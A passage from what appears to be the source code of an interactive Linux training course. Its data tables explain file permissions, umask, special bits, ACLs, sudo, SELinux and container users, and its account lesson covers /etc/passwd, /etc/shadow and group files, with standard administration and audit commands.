[["644", "Owner rw, group r, others r.", "Normal files: web pages, documents.", "Result of the usual umask 022 on new files."], ["600", "Owner rw only.", "Private keys, .env files, token files.", "SSH refuses private keys that are more open."], ["755", "Owner rwx, group and others r-x.", "Programs, scripts, public folders.", "The usual default for new folders."], ["700", "Owner rwx only.", "~/.ssh, private working folders.", "Locks everyone else out."], ["640", "Owner rw, group r, others none.", "Config files with secrets read by a service group.", "Shape of /etc/shadow on many systems."], ["750", "Owner rwx, group r-x, others none.", "Application and team folders.", "Common for service directories."], ["664 / 775", "Owner and group can write.", "Shared team files and folders.", "Combine with a dedicated group and the SGID bit."], ["400 / 440", "Read only.", "Locked-down keys and sudoers fragments.", "Even the owner must chmod before editing."], ["777 / 666", "Everyone can write.", "Almost never correct.", "The classic quick fix that opens a security hole."], ["Symbolic: u g o a + - =", "u user, g group, o others, a all. + adds, - removes, = sets exactly.", "chmod u+x run.sh ;  chmod go-rwx secret ;  chmod a=r notice.txt", "Safer than numbers when you change a single bit."], ["-R and capital X", "-R recurses. X adds execute only to folders and files that are already executable.", "chmod -R u+rwX,g+rX,o-rwx app/", "Avoids making every data file executable."]]}, {"label": "Ownership", "tag": "INTERMEDIATE", "title": "Owners, groups and chown", "text": "Permissions are only useful if the right user and group own the file. Only root can change the owner. A user has one primary group, which new files get, and any number of supplementary groups. Group changes apply from the next login.", "idea": "usermod -aG adds a group. Forgetting -a removes the user from every other group.", "scene": {"k": 4}, "cols": ["Does", "Example", "Why it matters"], "rows": [["chown user file", "Change the owner. Needs root.", "sudo chown alice report.txt", "Ownership decides who may chmod and who counts as the owner set."], ["chown user:group file", "Change owner and group together.", "sudo chown www-data:www-data /var/www/html", "Services must own the files they write."], ["chgrp group file", "Change only the group.", "sudo chgrp devs /srv/shared", "An owner may change to a group they belong to."], ["chown -R", "Apply to a whole tree.", "sudo chown -R app:app /srv/app", "Check the path twice. chown -R on / or /etc breaks a system."], ["Primary and supplementary groups", "The primary group is stamped on new files. Supplementary groups add access.", "id alice shows uid=1001 gid=1001 groups=1001,27(sudo),998(docker)", "Membership of docker or sudo is effectively root-level power."], ["usermod -aG group user", "Append a user to a supplementary group.", "sudo usermod -aG devs alice", "Without -a you replace all existing groups."], ["newgrp, sg, id, groups", "Switch group in this shell, run one command as a group, show identity.", "newgrp devs", "Useful to test access without logging out."], ["UID and GID", "The numbers are what the kernel checks. Names are labels. UID 0 is root.", "ls -n shows the numbers.", "Containers and NFS match by number, so the same name can mean different users."]]}, {"label": "umask", "tag": "INTERMEDIATE", "title": "umask: the default for new files", "text": "New files start from 666 and new folders from 777, then umask removes bits. With umask 022 files become 644 and folders 755. A stricter umask such as 077 makes everything private by default. It only affects files created afterwards.", "idea": "Set a safe umask for service accounts and scripts, then verify what they create.", "scene": {"k": 5}, "cols": ["Means", "Result", "Why it matters"], "rows": [["Base permissions", "New files start at 666 and new folders at 777.", "Files are never created executable.", "Execute must be added on purpose."], ["umask 022", "Removes write from group and others.", "Files 644, folders 755.", "The common default. Everyone can read what you create."], ["umask 027", "Removes write from group and everything from others.", "Files 640, folders 750.", "A good default for servers."], ["umask 077", "Removes everything from group and others.", "Files 600, folders 700.", "Best for personal accounts and secrets."], ["umask 002", "Removes write from others only.", "Files 664, folders 775.", "Used with per-user groups for team work."], ["Where it is set", "In the shell with umask 027, per user in ~/.bashrc, system-wide in /etc/profile and /etc/login.defs, and for services with UMask= in the unit file.", "UMask=0027 in a systemd service", "Cron and services may use a different umask than your shell."], ["Limit", "It never changes existing files.", "Fix old files with chmod.", "A new umask does not repair earlier mistakes."]]}, {"label": "Path rule", "tag": "INTERMEDIATE", "title": "Why you get Permission denied", "text": "Access depends on the whole path, on who the process really runs as, and on things other than the mode. Work through the checklist in order instead of guessing and running chmod 777.", "idea": "namei -l path shows the permissions of every folder on the way to the file.", "scene": {"k": 6}, "cols": ["Meaning", "Command to check", "Why it matters"], "rows": [["Every parent needs x", "To open /srv/app/data.txt you need x on /, /srv and /srv/app.", "namei -l /srv/app/data.txt", "The most common hidden cause of Permission denied."], ["Home folders", "/home/alice at mode 700 blocks other users even if the file inside is 644.", "ls -ld /home/alice", "Web servers fail here when they serve from a home folder."], ["Who the process runs as", "Services run as their own user, not as you.", "systemctl show -p User nginx; ps -o user,cmd -p PID", "Test as that user: sudo -u www-data cat file."], ["Read-only mount or flags", "A read-only mount or the immutable flag blocks writes, even for root.", "mount | grep \" ro,\"; lsattr file", "Looks like a permission error but is not about the mode."], ["SELinux or AppArmor", "A mandatory policy can deny what the mode allows.", "ls -Z; ausearch -m avc -ts recent; journalctl | grep apparmor", "If modes look right, read the security logs."], ["Group change not active", "Group membership is read at login.", "id (current) versus getent group name", "Log out and in, or use newgrp, after usermod -aG."], ["Test quickly", "Try the real action as the real user.", "sudo -u alice test -r /path/file && echo ok", "Faster than guessing and changing modes."]]}, {"label": "Special bits", "tag": "ADVANCED", "title": "SUID, SGID and the sticky bit", "text": "Three extra bits change how permissions behave. SUID runs a program as its owner, SGID makes new files in a folder inherit its group, and the sticky bit lets only owners delete their own files in a shared folder. In ls output they replace an x with s or t.", "idea": "A root-owned SUID program that can be abused is a direct path to root. Audit them.", "scene": {"k": 7}, "cols": ["Means", "Example", "Why it matters"], "rows": [["SUID (4000)", "On a program: it runs with the permissions of its owner, not the caller.", "-rwsr-xr-x root root /usr/bin/passwd", "How a normal user can change their own password in a root-only file. Any flaw becomes root access."], ["SGID on a program (2000)", "The program runs with its group.", "-rwxr-sr-x root crontab /usr/bin/crontab", "Gives limited access to a group-owned resource."], ["SGID on a folder (2000)", "New files and folders inherit the folder's group.", "chmod 2775 /srv/shared", "The key to team folders where everyone shares one group."], ["Sticky bit (1000)", "In a folder, only the file owner, the folder owner or root may delete or rename a file.", "drwxrwxrwt /tmp", "Lets everyone write to /tmp without deleting each other's files."], ["Capital S or T", "The special bit is set but the execute bit is not.", "-rwSr--r-- or drwxrwxrwT", "Usually a mistake. Add x or remove the bit."], ["Setting them", "Symbolic: chmod u+s, g+s, +t. Octal: add a leading digit.", "chmod 4755 tool ;  chmod 2770 dir ;  chmod 1777 drop", "Check with ls -l after setting."], ["Limits", "The kernel ignores SUID and SGID on shell scripts. A mount with nosuid ignores them everywhere.", "mount -o nosuid /dev/sdb1 /data", "Use nosuid on data disks and /tmp."], ["Auditing", "List every SUID and SGID file and review it.", "find / -xdev \\( -perm -4000 -o -perm -2000 \\) -type f 2>/dev/null", "Unknown entries, or any in /tmp or a home folder, are a red flag."]]}, {"label": "ACLs", "tag": "ADVANCED", "title": "ACLs and file attributes", "text": "Classic permissions allow one owner and one group. Access control lists add rules for extra users and groups on the same file. The mask limits the effective rights, and default ACLs make new files in a folder inherit rules. A + at the end of the mode in ls -l means an ACL exists. File attributes such as immutable add a different kind of protection.", "idea": "If ls -l looks fine but access differs, run getfacl. Also check lsattr.", "scene": {"k": 8}, "cols": ["Does", "Example", "Why it matters"], "rows": [["getfacl file", "Show every ACL entry, the mask and defaults.", "getfacl /srv/app/report.txt", "Reveals access that the mode string hides."], ["setfacl -m u:alice:rw file", "Grant a specific user rights without changing owner or group.", "setfacl -m u:alice:rw report.txt", "Exactly what ACLs are for: one-off access."], ["setfacl -m g:devs:rx dir", "Grant a group rights on a folder.", "setfacl -m g:auditors:rx /var/log/app", "Read-only access for auditors without changing ownership."], ["setfacl -x / -b", "Remove one entry, or remove all entries.", "setfacl -x u:alice report.txt ;  setfacl -b report.txt", "Clean up temporary access."], ["Default ACL (-d)", "New files and folders inside inherit the entry.", "setfacl -d -m g:devs:rwx /srv/shared", "Makes shared folders work without chmod every time."], ["The mask", "The ceiling for all extra entries and the group.", "mask::r-- means effective access is read at most", "chmod on the group bits changes the mask and can silently shrink rights."], ["chattr +i / +a", "Immutable: no change, delete, rename or link, even for root. Append-only: data may only be added.", "sudo chattr +i /etc/resolv.conf; lsattr file", "Protects critical files and logs. Attackers may clear it, so audit it."], ["Copying keeps ACLs?", "Not by default. Use the right flags.", "cp -a, rsync -aA, tar --acls --xattrs", "A restore without ACL flags loses them."]]}, {"label": "sudo", "tag": "ADVANCED", "title": "root, sudo and least privilege", "text": "root (UID 0) bypasses permission checks, so you want to use it rarely and for one command at a time. sudo grants specific rights and logs each use. Edit the rules with visudo, which validates the syntax. Prefer narrow rules to full root, and give programs just the capability they need instead of making them SUID root.", "idea": "Grant the single command a person needs, not ALL.", "scene": {"k": 9}, "cols": ["Means", "Example", "Why it matters"], "rows": [["root, su, sudo", "root is UID 0. su switches user. sudo runs one command with elevated rights and logs it.", "sudo systemctl restart nginx ;  sudo -i", "Every sudo use leaves a line in the auth log."], ["visudo", "Edits /etc/sudoers with a syntax check so you cannot lock yourself out.", "sudo visudo ;  sudo visudo -cf /etc/sudoers.d/90-deploy", "A syntax error in sudoers can break all sudo access."], ["A narrow rule", "Allow a user exactly one command.", "deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart app", "Far safer than giving ALL commands."], ["/etc/sudoers.d/", "Drop-in files, one per team or role. Mode 440 root:root.", "/etc/sudoers.d/90-deploy", "Easy to review, add and remove."], ["sudo -l", "List what the current user may run.", "sudo -l", "First step in an access review."], ["Capabilities", "Give a program one specific power rather than all of root.", "sudo setcap cap_net_bind_service=+ep /usr/local/bin/app; getcap /usr/local/bin/app", "Lets an app bind port 80 without running as root."], ["Service accounts", "Accounts for programs, with no login shell and no password.", "sudo useradd -r -s /usr/sbin/nologin appsvc", "Limits damage if the service is compromised."], ["Locking accounts", "Disable a password or the whole account.", "sudo passwd -l alice ;  sudo usermod -L -e 1 alice", "Quick containment during an incident."]]}, {"label": "SELinux and containers", "tag": "EXPERT", "title": "SELinux, AppArmor and container permissions", "text": "Beyond owner, group and mode there is mandatory access control. SELinux (RHEL family) and AppArmor (Ubuntu, Debian, SUSE) restrict what a program may touch regardless of file modes. In containers, the user ID inside the container decides access to mounted files, so run as non-root and match the IDs on volumes.", "idea": "If modes and ACLs are correct but access still fails, read the SELinux or AppArmor denials.", "scene": {"k": 10}, "cols": ["Does", "Example", "Why it matters"], "rows": [["SELinux status", "Check the mode: Enforcing, Permissive or Disabled.", "getenforce ;  sestatus", "Enforcing blocks policy violations even for root."], ["SELinux labels", "Every file has a context. A wrong label blocks a service even with perfect modes.", "ls -Z /var/www/html ;  restorecon -Rv /var/www/html", "The fix is usually restorecon, not chmod."], ["SELinux denials", "Find what was blocked and why.", "sudo ausearch -m avc -ts recent ;  sudo journalctl -t setroubleshoot", "Do not disable SELinux. Fix the label or a boolean."], ["AppArmor", "Profiles restrict what a named program can read, write and run.", "sudo aa-status ;  /etc/apparmor.d/", "A denied access appears in the kernel log or journal."], ["Hardening mounts", "Mount options remove whole classes of abuse.", "/tmp ext4 defaults,nosuid,noexec,nodev 0 0", "Stops SUID tools and programs running from temporary folders."], ["Docker and users", "Containers run as root by default. Choose a non-root user.", "docker run --user 1000:1000 --read-only --cap-drop ALL image", "Limits what an escaped process can do."], ["Volume ownership", "A bind mount keeps the host UID and GID numbers.", "chown 1000:1000 ./data  then  -v ./data:/data", "Permission denied in a container is usually a UID mismatch."], ["Kubernetes", "Set the user and group of the pod and its volumes.", "securityContext: runAsNonRoot: true, runAsUser: 1000, fsGroup: 2000, readOnlyRootFilesystem: true", "The cluster equivalent of chown and chmod."]]}, {"label": "Recipes", "tag": "PRACTICE", "title": "Correct permissions for common jobs", "text": "These are settings you can apply straight away. They follow one rule: owner and group get what the job needs, others get nothing unless the file is meant to be public.", "idea": "Start closed (600 or 700), then open only what is needed.", "scene": {"k": 11}, "cols": ["What and mode", "Commands", "Why it matters"], "rows": [["SSH keys", "Lock down the folder and key files. SSH refuses loose permissions. Mode: 700 folder, 600 secrets.", "chmod 700 ~/.ssh; chmod 600 ~/.ssh/authorized_keys ~/.ssh/id_ed25519; chmod 644 ~/.ssh/id_ed25519.pub", "Home folder must not be group or world writable."], ["Web root", "Code owned by a deploy user, readable by the web server group, nothing for others. Mode: 750 dirs, 640 files.", "sudo chown -R deploy:www-data /var/www/app; find /var/www/app -type d -exec chmod 750 {} +; find /var/www/app -type f -exec chmod 640 {} +", "The web server should not be able to edit its own code."], ["Upload folder", "Only the folder the app writes to is writable by the web user. Mode: 750.", "sudo chown www-data:www-data /var/www/app/uploads; chmod 750 /var/www/app/uploads", "Add noexec at the mount if possible so uploads cannot run."], ["Shared team folder", "A group owns it and new files inherit the group. Mode: 2770.", "sudo groupadd devs; sudo chgrp devs /srv/shared; sudo chmod 2770 /srv/shared; sudo usermod -aG devs alice", "Optionally add a default ACL for exact control."], ["Secrets and .env", "Readable only by the service account. Mode: 600 or 640.", "chmod 600 .env; or sudo chown root:app /etc/app/secret; sudo chmod 640 /etc/app/secret", "Never commit secrets, and never make them world-readable."], ["Logs", "Written by the app, read by the admin group. Mode: 750 dir, 640 files.", "sudo chown app:adm /var/log/app; sudo chmod 750 /var/log/app; logrotate: create 640 app adm", "Logs often contain tokens and personal data."], ["Scripts run by root or cron", "Owned by root and not writable by anyone else. Mode: 750.", "sudo chown root:root /usr/local/bin/backup.sh; sudo chmod 750 /usr/local/bin/backup.sh", "A world-writable script run by root is a privilege escalation path."], ["sudoers drop-in", "Correct owner and mode, then validate. Mode: 440.", "sudo chown root:root /etc/sudoers.d/90-deploy; sudo chmod 440 /etc/sudoers.d/90-deploy; sudo visudo -cf /etc/sudoers.d/90-deploy", "A bad file can break sudo for everyone."]]}, {"label": "Audit and fix", "tag": "EXPERT", "title": "Auditing and repairing permissions", "text": "Regular checks find mistakes before attackers do. When permissions have been damaged by a bad chmod -R, restore them from the package database or from a saved copy, never by guessing.", "idea": "Save a permission snapshot of important folders: getfacl -R /etc > etc.acl", "scene": {"k": 12}, "cols": ["Looking for", "Command", "Why it matters"], "rows": [["World-writable files", "Anyone can change them.", "sudo find / -xdev -type f -perm -0002 2>/dev/null", "Almost always a mistake or an attacker."], ["Writable folders without sticky", "Users could delete each other's files.", "sudo find / -xdev -type d -perm -0002 ! -perm -1000 2>/dev/null", "Shared folders need the sticky bit."], ["SUID and SGID files", "Programs that run with extra rights.", "sudo find / -xdev \\( -perm -4000 -o -perm -2000 \\) -type f 2>/dev/null", "Review any that you cannot explain."], ["Files with no valid owner", "Left over from deleted users or an odd restore.", "sudo find / -xdev \\( -nouser -o -nogroup \\) 2>/dev/null", "Orphaned IDs may be reused by a new account."], ["Recent changes in config", "Spot unexpected edits.", "sudo find /etc -mtime -2 -type f", "Matches an incident timeline."], ["Verify against the package", "Compare modes and owners with what the package installed.", "sudo dpkg --verify ;  sudo rpm -Va", "Detects damaged and modified system files."], ["Reset defaults", "Restore package permissions and SELinux labels.", "sudo dpkg-statoverride --list ;  sudo rpm --setperms package ;  sudo restorecon -Rv /path", "Safer than guessing a mode."], ["Baseline and restore", "Save permissions and ACLs so you can undo a mistake.", "getfacl -R /etc > etc.acl ;  then ;  setfacl --restore=etc.acl", "Fixes a bad recursive chmod or chown quickly."], ["Rules to live by", "Never chmod -R 777. Never chown -R on / or /etc. Test on one file first.", "", "Most outages from permissions come from a recursive command."]]}]
});
/* ---------- Users, groups and account files lesson ---------- */
var ACCM=[[["Level", "Beginner"], ["root", "UID 0"], ["People", "1000 and up"], ["Command", "id"]], [["Level", "Beginner"], ["File", "/etc/passwd"], ["Fields", "7, colon separated"], ["Mode", "644 root:root"]], [["Level", "Intermediate"], ["File", "/etc/shadow"], ["Fields", "9"], ["Mode", "640 root:shadow"]], [["Level", "Intermediate"], ["File", "/etc/group"], ["Fields", "4"], ["Mode", "644 root:root"]], [["Level", "Intermediate"], ["Create", "useradd -m"], ["Change", "usermod"], ["Remove", "userdel -r"]], [["Level", "Intermediate"], ["Create", "groupadd"], ["Members", "gpasswd -a"], ["Take effect", "next login"]], [["Level", "Intermediate"], ["Ageing", "chage"], ["Strength", "pam_pwquality"], ["Lockout", "pam_faillock"]], [["Level", "Intermediate"], ["Rules", "/etc/sudoers"], ["History", "last, lastb"], ["Logs", "auth.log or secure"]], [["Level", "Advanced"], ["Startup", "~/.bashrc"], ["Lookup", "nsswitch.conf"], ["SSH", "authorized_keys"]], [["Level", "Expert"], ["Check", "UID 0, empty hashes"], ["Review", "sudo, docker"], ["Respond", "lock, kill, rotate"]]];
var ACCN=[[["root", "UID 0", "shield", "bad"], ["system users", "UID 1-999", "gear", "ok"], ["normal users", "UID 1000+", "user", "run"], ["nobody", "UID 65534", "user", "ok"], ["groups", "GID numbers", "folder", "ok"], ["id", "show identity", "key", "ok"]], [["name", "field 1", "user", "run"], ["x", "field 2", "key", "ok"], ["UID", "field 3", "file", "ok"], ["GID", "field 4", "folder", "ok"], ["comment", "field 5", "file", "ok"], ["home and shell", "fields 6 and 7", "gear", "ok"]], [["name", "field 1", "user", "run"], ["hash", "field 2", "key", "bad"], ["last change", "field 3", "clock", "ok"], ["min / max", "fields 4 and 5", "gear", "ok"], ["warn / inactive", "fields 6 and 7", "file", "ok"], ["expire", "field 8", "shield", "ok"]], [["group name", "field 1", "folder", "run"], ["x", "field 2", "key", "ok"], ["GID", "field 3", "file", "ok"], ["members", "field 4", "user", "ok"], ["/etc/gshadow", "admins, passwords", "lock", "ok"], ["getent group", "full lookup", "gear", "ok"]], [["useradd", "create", "user", "run"], ["usermod", "change", "gear", "ok"], ["userdel -r", "remove", "shield", "ok"], ["passwd", "set password", "key", "ok"], ["/etc/skel", "home template", "folder", "ok"], ["login.defs", "defaults", "file", "ok"]], [["groupadd", "create group", "folder", "run"], ["gpasswd -a", "add member", "user", "ok"], ["gpasswd -d", "remove member", "user", "ok"], ["groupmod", "rename or renumber", "gear", "ok"], ["groupdel", "delete", "shield", "ok"], ["newgrp", "switch now", "key", "ok"]], [["chage", "ageing rules", "clock", "run"], ["passwd -l / -u", "lock, unlock", "lock", "ok"], ["pam_pwquality", "strength rules", "shield", "ok"], ["pam_faillock", "lock after failures", "key", "ok"], ["SSH keys", "no passwords", "key", "ok"], ["MFA", "second factor", "user", "ok"]], [["sudoers", "who may sudo", "key", "run"], ["su", "switch user", "user", "ok"], ["who / w", "current logins", "server", "ok"], ["last", "login history", "clock", "ok"], ["lastb", "failed logins", "shield", "bad"], ["lastlog", "last login each user", "file", "ok"]], [["/etc/shells", "valid login shells", "file", "run"], ["nsswitch.conf", "where to look up users", "gear", "ok"], ["limits.conf", "resource limits", "clock", "ok"], ["~/.bashrc, ~/.profile", "login scripts", "user", "ok"], ["authorized_keys", "SSH access", "key", "bad"], ["subuid / subgid", "container ids", "container", "ok"]], [["UID 0 accounts", "more than root?", "shield", "bad"], ["empty passwords", "no hash", "key", "bad"], ["sudo members", "who is admin", "user", "ok"], ["unused accounts", "never logged in", "clock", "ok"], ["keys", "authorized_keys", "file", "ok"], ["respond", "lock and kill", "gear", "run"]]];
var ACCC=["Numbers decide, names are labels", "name:x:UID:GID:comment:home:shell", "name:hash:lastchg:min:max:warn:inactive:expire:", "name:x:GID:member1,member2", "Use the tools, not hand edits", "Create, add members, share a folder", "Policy: strong, ageing, locked on abuse", "Who can become root, who logged in", "More files that affect accounts", "Audit regularly, respond fast"];
function ACCMetrics(s){return ACCM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawACC(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=ACCN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,ACCC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'accounts',icon:'user',parts:[["user", {}, "User", "An account with a UID, a primary group, a home folder and a shell."], ["folder", {}, "Group", "A named set of users, used to share access."], ["key", {}, "/etc/shadow", "Holds the password hashes and ageing rules. Only root reads it."], ["lock", {}, "Least privilege", "Give each user and service only the groups and rights the job needs."]],name:'Users, groups and account files',
  blurb:"Every file that defines Linux users and groups, field by field: /etc/passwd, shadow, group and gshadow, plus the tools, password policy, sudo and an audit checklist.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risky"]],
  draw:drawACC,metrics:ACCMetrics,
  steps:[{"label": "Account types", "tag": "BASICS", "title": "User types, UIDs and GIDs", "text": "Linux identifies users and groups by numbers. The kernel checks the number, and names are only labels from files such as /etc/passwd. UID 0 is root with unlimited power. Low numbers belong to system accounts for services, and ordinary people start at 1000 on most distributions.", "idea": "Anything with UID 0 is root, whatever its name. Check for extras.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["root (UID 0)", "The superuser. Permission checks do not apply to it.", "uid=0(root) gid=0(root)", "Any account with UID 0 is a root account. Attackers add one to hide."], ["System accounts (UID 1 to 999)", "Accounts for services and daemons, usually with no login shell.", "www-data, sshd, mysql, daemon, syslog", "A service that runs as its own user limits the damage if it is hacked."], ["Normal users (UID 1000 and up)", "Real people. The limits are UID_MIN and UID_MAX in /etc/login.defs.", "alice uid=1001", "Each gets a home folder and a private group by default."], ["nobody (65534)", "An account with no rights, used for unprivileged tasks.", "nobody:x:65534:65534", "NFS and some tools map unknown users to it."], ["Groups and GIDs", "Named collections of users. Every user has one primary group and any number of supplementary groups.", "id alice -> groups=1001(alice),27(sudo),998(docker)", "Group membership is how access is shared and how privileges are granted."], ["id, whoami, groups, getent", "Show who you are, and look up users and groups from every source (files, LDAP, SSSD).", "id ;  getent passwd alice ;  getent group sudo", "Use getent rather than reading the files, so network users appear too."]]}, {"label": "/etc/passwd", "tag": "FILES", "title": "/etc/passwd: the account list, field by field", "text": "/etc/passwd has one line per account with seven fields separated by colons. It is readable by everyone because programs need to map numbers to names. It does not hold passwords any more: the x in the second field means the hash lives in /etc/shadow.", "idea": "alice:x:1001:1001:Alice Doe:/home/alice:/bin/bash has seven fields: name, x, UID, GID, comment, home, shell.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["1. Login name", "The account name used to log in.", "alice", "Names are case sensitive and normally lower case."], ["2. Password marker", "x means the hash is in /etc/shadow. * or ! means no password login.", "x", "If a real hash appears here, the system is old or misconfigured."], ["3. UID", "The numeric user ID.", "1001", "What the kernel actually checks. Two names with one UID are the same user."], ["4. Primary GID", "The numeric ID of the primary group from /etc/group.", "1001", "New files get this group."], ["5. Comment (GECOS)", "Full name or description. Shown by finger and used in email.", "Alice Doe,Room 2,,", "Free text, not used for access."], ["6. Home directory", "Where the user starts and where their files and dotfiles live.", "/home/alice", "A wrong or missing home breaks login and SSH keys."], ["7. Login shell", "The program started at login. /usr/sbin/nologin or /bin/false blocks interactive login.", "/bin/bash ;  /usr/sbin/nologin", "Service accounts should use nologin."], ["Checks", "Find extra root accounts, and accounts that can log in.", "awk -F: '$3==0' /etc/passwd ;  grep -v nologin /etc/passwd", "A second UID 0 or an unknown user with a shell is a red flag."], ["Safe editing", "Use tools so locks and formats stay correct.", "sudo vipw ;  sudo pwck", "Hand edits without a lock can corrupt the file."]]}, {"label": "/etc/shadow", "tag": "FILES", "title": "/etc/shadow: passwords and ageing", "text": "/etc/shadow holds the password hashes and the ageing rules, one line per account with nine fields. Only root (and the shadow group) can read it, which is why password cracking needs a stolen copy. A ! or * in the hash field means the account has no usable password.", "idea": "The $6$ or $y$ prefix tells you the hash type. A leading ! means the account is locked.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["1. Name", "Must match a name in /etc/passwd.", "alice", "Orphan lines are a sign of a bad edit."], ["2. Password hash", "The salted, hashed password. ! in front means locked. * or ! alone means no password login.", "$y$j9T$...  !$6$...  *", "$1$ MD5 and $5$ SHA-256 are weak or old. $6$ SHA-512, $y$ yescrypt and $2b$ bcrypt are current."], ["3. Last change", "Days since 1 Jan 1970 when the password last changed.", "19800", "0 forces a change at next login."], ["4. Minimum age", "Days before the password may be changed again.", "0", "Stops users cycling back to an old password at once."], ["5. Maximum age", "Days until the password must be changed. 99999 means never.", "90", "The basis of rotation policies."], ["6. Warning", "Days of warning before expiry.", "7", "Gives users time to change it."], ["7. Inactive", "Days after expiry before the account locks.", "14", "Closes forgotten accounts."], ["8. Expire date", "Day number when the whole account is disabled.", "20100", "Good for contractors and temporary accounts."], ["9. Reserved", "Unused.", "(empty)", "Always empty."], ["Protection", "Only root and the shadow group may read it.", "-rw-r----- root shadow /etc/shadow", "If it is world-readable, passwords can be cracked offline. Check the mode in audits."], ["Viewing ageing", "Use chage instead of reading the raw file.", "sudo chage -l alice", "Shows dates in plain language."]]}, {"label": "/etc/group", "tag": "FILES", "title": "/etc/group and /etc/gshadow", "text": "/etc/group lists every group with four fields: name, a password marker, the GID and a comma-separated list of supplementary members. Users whose primary group this is are not listed in the last field. /etc/gshadow is the protected twin that holds group passwords and group administrators.", "idea": "Membership of sudo, wheel, docker and adm is a privilege. Review those lines often.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Line format", "Four fields separated by colons.", "devs:x:1005:alice,bob", "Users listed here get the group as a supplementary group."], ["1. Group name", "The name of the group.", "devs", "Used by chgrp and in ls -l output."], ["2. Password marker", "x means any group password is in /etc/gshadow. Group passwords are rarely used.", "x", "If empty, no password exists."], ["3. GID", "The numeric group ID.", "1005", "What the kernel actually checks."], ["4. Members", "Supplementary members, comma separated, no spaces.", "alice,bob", "A user whose primary group this is may not appear here."], ["/etc/gshadow", "Group password hash, group administrators and members. Readable by root and shadow.", "devs:!:alice:alice,bob", "Administrators can add or remove members with gpasswd."], ["Privileged groups", "Membership gives powerful access.", "sudo or wheel (sudo rights), docker (root equivalent), adm (read logs), shadow, disk, lxd", "docker or lxd membership is effectively root. Treat it like sudo."], ["Service groups", "Groups used by services to share files.", "www-data, nginx, syslog, ssl-cert, mysql", "Give a service read access through its group rather than world permissions."], ["Checks", "Verify the group files and list members.", "sudo grpck ;  getent group sudo ;  members devs", "grpck finds duplicate or broken entries."]]}, {"label": "Create users", "tag": "MANAGE", "title": "useradd, usermod and userdel", "text": "Use the standard tools to create and change accounts so the files, the home folder and the locks stay correct. useradd is the low-level command, adduser is a friendlier wrapper on Debian and Ubuntu. Defaults come from /etc/default/useradd, /etc/login.defs and the /etc/skel template.", "idea": "useradd -m -s /bin/bash alice then passwd alice. Without -m there is no home folder.", "scene": {"k": 4}, "cols": ["Does", "Example", "Why it matters"], "rows": [["useradd -m -s /bin/bash alice", "Create a user with a home folder and a login shell.", "sudo useradd -m -s /bin/bash -c \"Alice Doe\" alice", "-m creates /home/alice from /etc/skel. -s sets the shell. -c sets the comment."], ["useradd options", "-u UID, -g primary group, -G extra groups, -d home, -e expiry date, -r system account, -M no home.", "sudo useradd -r -s /usr/sbin/nologin -M appsvc", "Use -r and nologin for service accounts."], ["passwd alice", "Set or change a password. Prompts twice, so nothing is typed on the command line.", "sudo passwd alice", "Never pass a password as a command argument."], ["usermod", "Change an existing account.", "sudo usermod -aG docker alice ;  -s /bin/zsh ;  -d /new/home -m ;  -L (lock) ;  -U (unlock) ;  -l newname", "Always use -aG when adding groups. Without -a you replace them."], ["userdel", "Delete an account. -r also removes the home folder and mail.", "sudo userdel -r olduser", "Files elsewhere stay and keep the old UID. Find them with find / -nouser."], ["adduser / deluser (Debian)", "Interactive helpers that call useradd and apply local policy.", "sudo adduser alice", "Prompts for the password and details."], ["/etc/skel", "Template files copied into every new home folder.", ".bashrc, .profile, .bash_logout", "Put company defaults here for new users."], ["/etc/default/useradd and /etc/login.defs", "Defaults for the shell, home base, UID range, password rules and UMASK.", "UID_MIN 1000, PASS_MAX_DAYS 90, UMASK 027, ENCRYPT_METHOD YESCRYPT", "Changing them sets policy for every new account."], ["Home folder mode", "The home is created 700 or 750, depending on the distribution.", "ls -ld /home/alice", "Make it 700 if other users must not browse it."]]}, {"label": "Groups tools", "tag": "MANAGE", "title": "groupadd, gpasswd and group workflows", "text": "Groups are how teams share access. Create a group, add members, and make the shared folder belong to it. Membership takes effect at the next login, so ask the user to log out and in, or use newgrp for the current shell.", "idea": "Group + SGID folder + mode 2770 is the standard shared-folder pattern.", "scene": {"k": 5}, "cols": ["Does", "Example", "Why it matters"], "rows": [["groupadd devs", "Create a new group. -r makes a system group, -g sets the GID.", "sudo groupadd devs", "First step of any team folder."], ["gpasswd -a user group", "Add a user to a group. -d removes, -M sets all members, -A names admins.", "sudo gpasswd -a alice devs ;  sudo gpasswd -d bob devs", "A clear alternative to usermod -aG."], ["usermod -aG", "Add one or more supplementary groups.", "sudo usermod -aG devs,docker alice", "Remember the -a."], ["groupmod", "Rename a group or change its GID.", "sudo groupmod -n engineering devs", "Changing a GID breaks files that use the old number. Fix with find -gid and chgrp."], ["groupdel", "Delete a group. It must not be anyone's primary group.", "sudo groupdel oldteam", "Check for files with that GID afterwards."], ["Show membership", "See groups for a user and members of a group.", "id alice ;  groups alice ;  getent group devs", "Run id from the user's own session to see the active groups."], ["newgrp / sg", "Switch the current group, or run one command with another group.", "newgrp devs ;  sg devs -c \"touch file\"", "Handy until the next login picks up the new membership."], ["Shared folder recipe", "Group owns the folder, SGID makes new files inherit it.", "sudo chgrp devs /srv/shared; sudo chmod 2770 /srv/shared", "Everyone in devs can read and write each other's files."]]}, {"label": "Passwords", "tag": "POLICY", "title": "Passwords, ageing and account locking", "text": "Password policy lives in several places: ageing in /etc/shadow and /etc/login.defs, strength rules in PAM (pam_pwquality), and lockouts in pam_faillock. Better still, use SSH keys for logins and add multi-factor authentication for anything important.", "idea": "Passwords are the weakest link. Prefer SSH keys, disable password login for SSH, and use MFA.", "scene": {"k": 6}, "cols": ["Does", "Example", "Why it matters"], "rows": [["chage -l alice", "Show ageing information in plain language.", "sudo chage -l alice", "Shows last change, expiry and inactivity."], ["chage options", "-M max days, -m min days, -W warning days, -I inactive days, 